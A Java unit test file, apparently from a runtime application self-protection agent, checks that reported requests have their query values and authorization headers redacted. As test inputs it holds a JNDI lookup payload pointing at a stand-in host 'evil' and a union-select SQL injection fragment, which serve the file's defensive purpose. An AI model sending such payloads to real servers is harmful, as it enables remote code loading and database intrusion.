package io.ohmyrasp.agent.rules.request;

import static org.junit.jupiter.api.Assertions.assertEquals;

import java.util.Collections;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import org.junit.jupiter.api.Test;

final class SharedRequestEvaluatorTest {
  /** A container reads each of these pieces as a parameter: one without a value, one without a name, one form-encoded. */
  @Test
  void theQueryWithholdsWhatItsParametersDo() {
    assertEquals("page=2&password=[redacted]&password=[redacted]",
        reported("request_default_credential", "page=2&password&password=").query());
    assertEquals("page=2&=[redacted]", reported("request_jndi_lookup", "page=2&=${jndi:ldap://evil/a}").query());
    assertEquals("CQL_FILTER=[redacted]&page=2",
        reported("request_ogc_filter_sql_injection", "CQL_FILTER=1+union+select+2&page=2").query());
  }

  @Test
  void aCredentialsHeaderKeepsOnlyItsScheme() {
    Map<String, String> headers = new LinkedHashMap<String, String>();
    headers.put("authorization", "Bearer aaaaaa.bbbbbb.cccccc");
    headers.put("x-de-token", "aaaaaa.bbbbbb.cccccc");
    headers.put("accept", "text/html");
    HttpRequestInput request = new HttpRequestInput("GET", "/api", "",
        Collections.<String, List<String>>emptyMap(), headers, "");
    assertEquals("{authorization=Bearer [redacted], x-de-token=[redacted], accept=text/html}",
        SharedRequestEvaluator.reported("request_jwt_verification_failure", request).headers().toString());
  }

  private static HttpRequestInput reported(String family, String query) {
    return SharedRequestEvaluator.reported(family, new HttpRequestInput("GET", "/geoserver/ows", query,
        Collections.<String, List<String>>emptyMap(), Collections.<String, String>emptyMap(), ""));
  }
}
